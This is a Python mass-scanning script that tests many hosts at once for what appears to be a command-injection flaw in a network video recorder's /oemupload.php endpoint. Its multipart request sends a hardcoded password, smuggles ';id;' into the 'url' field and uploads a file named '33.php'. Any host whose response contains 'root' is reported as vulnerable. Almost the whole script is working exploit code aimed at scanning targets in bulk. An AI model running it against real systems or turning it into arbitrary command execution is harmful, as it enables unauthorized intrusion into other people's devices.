import argparse
import textwrap
from colorama import init, Fore, Back, Style
from multiprocessing.dummy import Pool
import requests,warnings
import urllib3

urllib3.disable_warnings()
def main():
    banner=r"""
    .================================================================.
    ||                           SCANNER                            ||
    ||             Exp： Python3 Scanner.py -h                      ||
    |'--------------------------------------------------------------'|
    ||                           HEELO,WORLD                        ||
    |'=============================================================='|
    """
    print(banner)
    parser=argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter,epilog=textwrap.dedent('使用说明:将漏洞验证内容编写至POCS.py文件'))
    parser.add_argument("-u",dest="url",type=str,help="URL")
    parser.add_argument("-f",dest="file",type=str,help="FILE")
    parser.add_argument("-c",dest="exec",type=str,help="EXEC")
    args=parser.parse_args()
    urls=[]
    if args.url:
        if 'http' in args.url:
            urls.append(args.url)
        else:
            urls.append(f"http://{args.url}")
    elif args.file:
        try:
            with open(args.file,'r+',encoding='utf-8') as f:
                for domain in f:
                    domain=domain.strip()
                    if 'http' in domain:
                        urls.append(domain)
                    else:
                        urls.append(f"http://{domain}")
        except Exception as e:
            print(e)
    pool=Pool(30)
    pool.map(check,urls)
warnings.filterwarnings("ignore")
def check(domain):
    url=f"{domain}/oemupload.php"
    headers={'User-Agent':'Moziilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Content-Type':'multipart/form-data; boundary=----WebKitFormBoundaryYrqVrkjRl2AHEKXG'
    }
    data="""------WebKitFormBoundaryYrqVrkjRl2AHEKXG
Content-Disposition: form-data; name="pwd"

nvrmini2260
------WebKitFormBoundaryYrqVrkjRl2AHEKXG
Content-Disposition: form-data; name="url"

;id;
------WebKitFormBoundaryYrqVrkjRl2AHEKXG
Content-Disposition: form-data; name="file"; filename="33.php"
Content-Type: audio/mp3

1
------WebKitFormBoundaryYrqVrkjRl2AHEKXG--
    """
    try:
        response=requests.post(url=url,headers=headers,data=data,verify=False,timeout=3)
        response.encoding="utf-8"
        if response.status_code==200 and "root" in response.text:
            print(f"[+]漏洞存在:{domain}")
            return True
        else:
            print(f"[-]漏洞不存在:{domain}")
            return False
    except Exception as e:
        print(f"请求发生错误:{e}")
if __name__=='__main__':
    main()